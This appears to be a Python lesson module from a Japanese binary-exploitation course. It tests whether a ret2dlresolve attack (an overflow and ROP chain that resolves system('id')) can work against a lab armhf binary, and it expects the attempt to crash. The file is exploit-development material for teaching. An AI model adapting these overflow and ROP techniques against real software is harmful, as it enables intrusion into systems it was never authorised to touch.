"""ret2dlresolve は題材のリンカ配置では届かない（Lv21・理由つき SKIP）。

aarch64 Lv21 / x64 Lv21 と対になる講義。armhf では偽の `Elf32_Rel` を置ける書き込み可能
領域（`.bss`）が `.rel.plt` から **約 130KB 離れている**ため、32bit の `reloc_arg`
（`JMPREL` からの相対）で `_dl_fixup` が辿れる範囲に収まらない。

**実測（この段階が確かめること）**:
  * `.rel.plt` と `.bss` の距離（readelf）
  * pwntools も `Ret2dlresolve is likely impossible in this ELF` と言う
  * 実際に撃つと SIGSEGV
"""
import shutil
import subprocess

from pwn import ELF, ROP, Ret2dlresolvePayload

from .common import *

REASON = ".rel.plt と .bss が約130KB 離れており、32bit の reloc_arg では _dl_fixup が辿れない"


def run() -> bool:
    name = "hello_armhf_pivot"           # .bss に 4KB 読める題材
    elf = ELF(binary(name), checksec=False)
    readelf = shutil.which("arm-linux-gnueabihf-readelf") or shutil.which("readelf") or "arm-linux-gnueabihf-readelf"
    out = subprocess.run([readelf, "-SW", binary(name)],
                         capture_output=True, text=True, timeout=20).stdout
    def addr(sect):
        for line in out.splitlines():
            parts = line.split()
            # readelf の行は `[ 9] .rel.plt REL ...`。括弧のせいで parts[1] はセクション名に
            # ならないので、名前が含まれる行を拾う。
            if sect in parts:
                return int(parts[parts.index(sect) + 2], 16)
        return None

    rel = addr(".rel.plt")
    bss = addr(".bss")
    versym = addr(".gnu.version")
    dynsym = addr(".dynsym")
    plt0 = addr(".plt")
    if rel is None or bss is None or versym is None or dynsym is None or plt0 is None:
        log.failure(f"readelf から読めなかった（.rel.plt={rel} .bss={bss} .gnu.version={versym} .dynsym={dynsym} .plt={plt0}）")
        return False
    dist = bss - rel
    sym_idx = (bss - dynsym) // 16
    versym_probe = versym + 2 * sym_idx
    log.info(
        f".rel.plt={rel:#x} .bss={bss:#x} 距離={dist:#x}（{dist}B） "
        f"sym_idx={sym_idx:#x} versym参照先={versym_probe:#x}"
    )

    dl = Ret2dlresolvePayload(elf, symbol="system", args=["id"], data_addr=elf.symbols["g_stage"])

    # (根拠1) pwntools の ROP.ret2dlresolve は r0 設定ガジェット不足＋大ギャップ警告で組めない。
    built = None
    try:
        rop = ROP(elf)
        rop.ret2dlresolve(dl)
        built = rop.chain()
    except Exception as e:                      # noqa: BLE001
        log.info(f"根拠1: pwntools ROP.ret2dlresolve が失敗: {e.__class__.__name__}: {e}")

    # (根拠2) 手動で g_stage に偽構造体を送り plt0 へ飛ばしても、_dl_fixup が
    # versym[sym_index]（0x10306 + 2*sym_idx ≒ 0x1437e、セグメント外の未マップ/不正領域）を
    # 参照するため SIGSEGV (rc=-11) で落ちる（T359）。
    pop_sys = elf.symbols["armhf_pop_syscall"]
    manual_chain = flat_arch(
        b"A" * 264,
        p32(pop_sys),
        p32(dist), p32(0), p32(0), p32(0),
        p32(plt0),
    )
    io = spawn(name)
    try:
        io.send(dl.payload.ljust(4096, b"\x00"))
        io.send(manual_chain)
        io.shutdown("send")
        io.recvall(timeout=8)
        rc = io.poll(block=True)
    finally:
        io.close()
    log.info(f"根拠2: 手動で plt0 ({plt0:#x}) に飛ばした実測 rc={rc}（期待値: -11 = SIGSEGV）")

    # 距離の下限（0x1F000 ≒ 124KB）に加え、pwntools 自動構築不可（built is None）と
    # 手動 plt0 呼び出しの SIGSEGV（rc == -11）のすべてを要求する（T359）。
    MIN_GAP = 0x1F000
    ok = dist > MIN_GAP and built is None and rc == -11
    if ok:
        log.success(f"この配置では成立しないことを確認（{REASON}）")
    else:
        log.failure(f"前提が変わった（dist={dist:#x}, built={built is not None}, rc={rc}）— SKIP の根拠を見直す")
    return ok
